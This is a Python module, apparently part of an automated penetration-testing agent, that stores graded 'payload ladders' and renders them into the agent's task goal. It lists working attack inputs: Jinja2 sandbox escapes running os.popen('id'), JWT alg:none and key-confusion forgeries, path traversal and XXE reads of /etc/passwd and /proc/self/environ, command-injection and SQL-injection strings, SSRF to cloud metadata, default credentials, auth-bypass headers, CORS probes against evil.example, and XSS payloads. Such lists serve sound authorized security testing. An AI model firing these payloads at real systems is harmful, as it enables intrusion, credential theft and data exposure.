#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""确定性 payload 阶梯表。

按攻击类型提供从低入侵探测到深入验证的候选载荷与说明，
直接注入任务 goal；仅提供候选变体，不判定漏洞是否成立（判定归 evidence_assert）。
"""
import json
import os

# 每个攻击类型一条阶梯。顺序有意义：从"最不可能触发防御"到"最可能拿数据"。
# 每条附带 why 说明探测意图。
LADDERS = {
    # 服务端模板注入
    "ssti": [
        ("probe",  "{{7*7}}",            "算术求值：最基础，不受沙箱限制影响"),
        ("probe",  "{{7*'7'}}",          "字符串乘法：Jinja2/Twig 特有，能区分引擎"),
        ("probe",  "${7*7}",             "EL/FreeMarker 语法"),
        ("probe",  "<%= 7*7 %>",         "ERB/Ruby 语法"),
        ("probe",  "#{7*7}",             "Ruby 插值语法"),
        ("engine", "{{7*7}}${7*7}<%=7*7%>", "多语法混合，一次辨认引擎"),
        ("engine", "{{self}}",           "Jinja2 上下文对象，能访问说明不是纯替换"),
        ("exploit","{{config}}",         "Jinja2 配置对象，能读环境变量"),
        ("exploit","{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                                         "Jinja2 沙箱逃逸（受限环境里通常失败，但值得一试）"),
        ("exploit","{{cycler.__init__.__globals__.os.popen('id').read()}}",
                                         "另一条逃逸路径，用 cycler 全局"),
        ("exploit","{{lipsum.__globals__['os'].popen('id').read()}}",
                                         "lipsum 也是常用跳板"),
    ],
    # JWT 算法层
    "jwt_alg": [
        ("probe",  "把 token 的 alg 改成 none、去掉签名段但保留结尾的点",
                   "CVE-2015-9235：服务端若信 alg 字段就完全跳过验签"),
        ("probe",  "alg 改成 None / NONE / nOnE（大小写变体）",
                   "有的库只做了小写比较"),
        ("exploit","用泄露的 HS256 密钥自签 role=admin 的 token",
                   "弱共享密钥：泄露一次就能伪造任意身份"),
        ("exploit","HS256 token 冒充 RS256：把 alg 改 HS256，用公钥当密钥签",
                   "算法混淆：公钥是公开的，等于任何人都能签"),
        ("exploit","kid 字段注入路径穿越（../../dev/null）或 SQL",
                   "kid 被拼进查密钥的路径/SQL 里"),
        ("exploit","jku / x5u 指向自己控制的 JWKS 地址",
                   "服务端如果去拉外部 JWKS，就用我自己的密钥"),
    ],
    # 路径穿越 / 文件读取
    "path_traversal": [
        ("probe",  "../../../../etc/passwd",            "明文，最基础"),
        ("probe",  "....//....//....//etc/passwd",      "双点双斜：躲开简单的 ../ 过滤"),
        ("probe",  "..%2f..%2f..%2fetc%2fpasswd",       "URL 编码斜杠"),
        ("probe",  "..%252f..%252f..%252fetc%252fpasswd","双重编码：躲开只解一次码的检查"),
        ("probe",  "%2e%2e%2f%2e%2e%2fetc%2fpasswd",    "点也编码"),
        ("probe",  "/etc/passwd",                        "绝对路径：有的实现只在有 ../ 时才检查"),
        ("probe",  "..%c0%af..%c0%afetc%c0%afpasswd",   "过长 UTF-8 编码（老版本 Tomcat/IIS）"),
        ("probe",  "....\\....\\etc\\passwd",            "反斜杠变体（Windows 栈）"),
        ("exploit","/proc/self/environ",                 "进程环境变量与启动上下文（或换成本目标已暴露的配置文件路径）"),
    ],
    # 命令注入
    "cmdi": [
        ("probe",  "127.0.0.1; id",        "分号：最基础"),
        ("probe",  "127.0.0.1|id",         "管道：WAF 常漏这个"),
        ("probe",  "127.0.0.1||id",        "或运算，前一条失败也执行"),
        ("probe",  "127.0.0.1&&id",        "与运算"),
        ("probe",  "127.0.0.1`id`",        "反引号"),
        ("probe",  "127.0.0.1$(id)",       "$() 子 shell"),
        ("probe",  "127.0.0.1%0aid",       "换行：绕过单行过滤"),
        ("probe",  "127.0.0.1%0d%0aid",    "CRLF"),
        ("probe",  "127.0.0.1$IFS;id",     "$IFS 当空格：躲开空格过滤"),
        ("probe",  "127.0.0.1;{id,}",      "花括号展开"),
        ("probe",  "127.0.0.1|id|",        "尾部再补一个管道（有的解析器要闭合）"),
        ("probe",  "127.0.0.1;sleep 5",    "盲注验证：看响应时间"),
    ],
    # SQL 注入
    "sqli": [
        ("probe",  "'",                              "单引号：看有没有报错"),
        ("probe",  "' OR '1'='1",                    "恒真"),
        ("probe",  "' OR 1=1-- -",                   "恒真 + 注释"),
        ("probe",  "1' AND '1'='2",                  "恒假对照（有差异才说明能注入）"),
        ("probe",  "1 AND SLEEP(5)",                 "时间盲注（前面别加引号，先试数字型）"),
        ("probe",  "1' AND SLEEP(5)-- -",            "时间盲注（字符型）"),
        ("probe",  "' UNION SELECT NULL-- -",        "先探列数"),
        ("probe",  "' UNION SELECT NULL,NULL,NULL-- -","逐列加"),
        ("probe",  "'/**/OR/**/1=1-- -",             "注释当空格：躲开空格过滤"),
        ("probe",  "' oR '1'='1",                    "大小写：躲开签名匹配（实测这类有效）"),
    ],
    # XXE
    "xxe": [
        ("probe",  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
                   "经典文件读取；注意**字段名**要指向目标真正读的那个（常见 xml/data/body/payload）"),
        ("probe",  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///proc/self/environ">]><r>&x;</r>',
                   "读取进程环境与配置上下文"),
        ("probe",  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://127.0.0.1:9000/x.dtd">%p;]><r/>',
                   "盲打：带外 DTD（需要自己起监听）"),
        ("probe",  '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % f SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><r>%f;</r>',
                   "PHP 封装器：目标不回显时的读法"),
    ],
    # SSRF
    "ssrf": [
        ("probe",  "http://127.0.0.1:80/",              "环回"),
        ("probe",  "http://localhost/",                  "hostname 变体"),
        ("probe",  "http://[::1]/",                      "IPv6 环回"),
        ("probe",  "http://169.254.169.254/latest/meta-data/",
                                                          "云元数据（AWS/阿里云）"),
        ("probe",  "http://127.0.0.1.nip.io/",           "DNS 重绑定：绕过 IP 黑名单"),
        ("probe",  "http://2130706433/",                 "十进制 IP：127.0.0.1 的另一种写法"),
        ("probe",  "http://0x7f000001/",                 "十六进制 IP"),
        ("probe",  "http://127.1/",                      "短写"),
    ],
    # IDOR / 越权
    "idor": [
        ("probe",  "把路径里的 id 换成相邻值（1/2/100/101）",
                   "IDOR 的核心就是换 ID，先看有没有归属校验"),
        ("probe",  "换成负数/0/极大值（-1/0/99999999）",
                   "边界值：有的实现只对正数做校验"),
        ("probe",  "换成 UUID 形态（00000000-0000-0000-0000-000000000000）",
                   "有的实现按 ID 格式分支处理"),
        ("probe",  "加上 ?owner=me / ?uid=1 之类的参数覆盖",
                   "参数污染：后端若优先取请求参数就绕过"),
    ],
    # 未授权访问
    "unauth_access": [
        ("probe",  "直接访问（不带任何认证头）",          "最基础：看是不是真的需要认证"),
        ("probe",  "带上一个伪造的/过期的 token",         "看校验是否只查存在性"),
        ("probe",  "X-Forwarded-For: 127.0.0.1",         "IP 白名单绕过：有的服务只信这个头"),
        ("probe",  "X-Real-IP: 127.0.0.1",               "同上，另一个常见头名"),
        ("probe",  "X-Original-URL / X-Rewrite-URL / X-Forwarded-Host: localhost",
                                                          "反向代理头部覆写与同机信任绕过"),
        ("probe",  "HEAD / OPTIONS 换方法",               "方法混淆：有的中间件只拦 GET"),
        ("probe",  "//internal/... 或 /./internal/...",   "路径规范化差异"),
    ],
    # 配置/版本泄露
    "config_disclosure": [
        ("probe",  "直接 GET（不带任何头）",             "看是不是匿名就返回"),
        ("probe",  "看响应体里有没有 build/version/commit/依赖版本/主机名/内网 IP",
                   "这些是判断能不能拿去打 CVE 的直接依据"),
        ("probe",  "试 /actuator/env、/actuator/configprops、/debug/vars",
                   "Spring/Go 这类栈会把环境变量整个吐出来"),
    ],
    # 认证绕过 / 默认凭据
    "auth_bypass": [
        ("probe",  "默认凭据组合（admin/admin、admin/password、test/test、guest/guest）",
                   "最常见也最有效；靶场/演示环境尤其"),
        ("probe",  "从别处泄露的账号（配置、注释、JS bundle、robots）拿来试",
                   "二次利用：前面泄露的用户名往往能登进去"),
        ("probe",  "登录响应里看是不是回显了 token/role/isAdmin",
                   "判断授权模型是不是只靠客户端声明"),
        ("probe",  "空密码 / 不传 password 字段 / password=null",
                   "有的实现把缺失字段当空值放行"),
        ("exploit","拿到 token 后改 alg:none 再访问受保护端点",
                   "见 jwt_alg 阶梯 —— 登录只是入口，JWT 才是授权层"),
    ],
    # 目录列表未授权
    "dir_listing": [
        ("probe",  "直接 GET 目录（带尾斜杠，不带认证）",
                   "autoindex 打开的话会直接列出全部文件"),
        ("probe",  "试 /..%2f 或 // 看能不能跳出当前目录",
                   "有的配置只挡了明文 ../"),
        ("probe",  "列出文件后挑备份/配置/日志类（.bak .sql .log .env .git）下载",
                   "目录列表本身价值有限，真正值钱的是里面的备份和配置"),
    ],
    # CORS
    "cors": [
        ("probe",  "Origin: https://evil.example",       "看是否原样回显"),
        ("probe",  "Origin: null",                       "null 源：有的实现会放行"),
        ("probe",  "Origin: https://<target-host>.evil.example",
                                                          "后缀匹配：检测 endsWith 式 Origin 校验绕过"),
        ("probe",  "Origin: https://evil.example + 带 Cookie",
                                                          "关键：看 Access-Control-Allow-Credentials"),
    ],
    # XSS
    "xss": [
        ("probe",  "<script>alert(1)</script>",           "最基础"),
        ("probe",  "<img src=x onerror=alert(1)>",        "事件处理器：绕过 script 标签过滤"),
        ("probe",  "<svg/onload=alert(1)>",               "另一个事件载体"),
        ("probe",  "\"><script>alert(1)</script>",        "闭合属性"),
        ("probe",  "javascript:alert(1)",                 "伪协议（hret/action 类属性）"),
        ("probe",  "{{7*7}}",                             "顺带试模板注入：反射点的引擎不一定只有 HTML"),
    ],
}

# 攻击类型 → 阶梯的映射（L1 的 attack 名可能是 lfi 之类，归一到阶梯名）
ALIAS = {
    "lfi": "path_traversal",
    "ssrf": "ssrf",
    "sqli": "sqli",
    "xss": "xss",
    "ssti": "ssti",
    "xxe": "xxe",
    "cmdi": "cmdi",
    "idor": "idor",
    "unauth_access": "unauth_access",
    "cors": "cors",
    "config_disclosure": "config_disclosure",
    "auth_bypass": "auth_bypass",
    "dir_listing": "dir_listing",
    # JWT 不在 L1 的攻击类型里 —— 它是"token 处理"层面的问题，
    # 由端点名（login/token/auth）或已有 token 触发，见 inject_hints()
}

# 端点特征 → 额外附带的阶梯（即使 L1 没给它排这类任务）
def extra_ladders(endpoint):
    """按端点名补阶梯：有些知识点不对应 L1 的攻击类型。"""
    e = (endpoint or "").lower()
    out = []
    if any(k in e for k in ("login", "token", "auth", "jwt", "session")):
        out.append(("jwt_alg", "端点涉及登录/token → 值得看 JWT 算法层"))
    return out


# 手写核心置于前列保证可靠与有序，提取词表接在后方补充深度；提取文件缺失时仅用手写核心。
_LADDER_JSON = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
    "knowledge", "derived", "payload-ladders.json")


def _load_extracted():
    try:
        with open(_LADDER_JSON, encoding="utf-8") as f:
            raw = json.load(f)
    except Exception:                                            # noqa: BLE001
        return {}
    out = {}
    for atk, items in (raw or {}).items():
        rows = []
        for it in items:
            payload = str(it.get("payload") or "").strip()
            if not payload:
                continue
            rows.append((it.get("tier") or "probe", payload,
                         "来自本地词表 %s" % (it.get("src") or "?")))
        out[atk] = rows
    return out


_EXTRACTED = _load_extracted()


def _merged(attack_name):
    """手写核心在前，提取的接在后（去重）。"""
    name = ALIAS.get((attack_name or "").lower(), (attack_name or "").lower())
    core = LADDERS.get(name) or []
    extra = _EXTRACTED.get(name) or []
    seen = {p for _t, p, _w in core}
    out = list(core)
    for tier, payload, why in extra:
        if payload in seen:
            continue
        seen.add(payload)
        out.append((tier, payload, why))
    return out


def _sample(attack_name, n):
    """按手写核心与提取素材对半分配配额；一侧不足时由另一侧补齐并截断至 n。"""
    name = ALIAS.get((attack_name or "").lower(), (attack_name or "").lower())
    core = LADDERS.get(name) or []
    extra = _EXTRACTED.get(name) or []
    if n is None:
        return list(core) + list(extra)

    # 没有提取素材的类型（unauth_access / idor 等）→ 全给手写
    if not extra:
        return list(core)[:n]

    # 按比例分配并相互补齐，最后硬截断到 n（含 n=1/2）。
    n_core = min(len(core), max(1, (n + 1) // 2))
    picked = list(core)[:n_core] + list(extra)[:max(0, n - n_core)]
    if len(picked) < n:
        # 一边不够就从另一边补
        used = set(picked)
        for x in list(extra) + list(core):
            if len(picked) >= n:
                break
            if x not in used:
                picked.append(x)
                used.add(x)
    return picked[:n]


def render(attack, endpoint=None, max_items=None):
    """把阶梯渲染成一段可直接塞进 task goal 的文本。

    返回 ""（这类没阶梯）或一段带层级的清单。
    只做加法：不改变调用方任何行为，调用方决定要不要拼进 goal。
    """
    name = ALIAS.get((attack or "").lower(), (attack or "").lower())
    ladder = _merged(name)
    blocks = []
    if ladder:
        items = _sample(name, max_items)
        lines = ["%-7s %s\n           ↳ %s" % (tier, pl, why)
                 for tier, pl, why in items]
        blocks.append((name, lines))
    for extra_name, reason in extra_ladders(endpoint):
        extra = LADDERS.get(extra_name)
        if not extra:
            continue
        items = extra if max_items is None else extra[:max_items]
        lines = ["%-7s %s\n           ↳ %s" % (tier, pl, why)
                 for tier, pl, why in items]
        blocks.append((extra_name + "（" + reason + "）", lines))
    if not blocks:
        return ""
    parts = []
    for title, lines in blocks:
        parts.append("【%s 阶梯】按层试，某一层拿到能证明的结果就停：" % title)
        parts.extend("  " + ln for ln in lines)
    return "\n".join(parts)
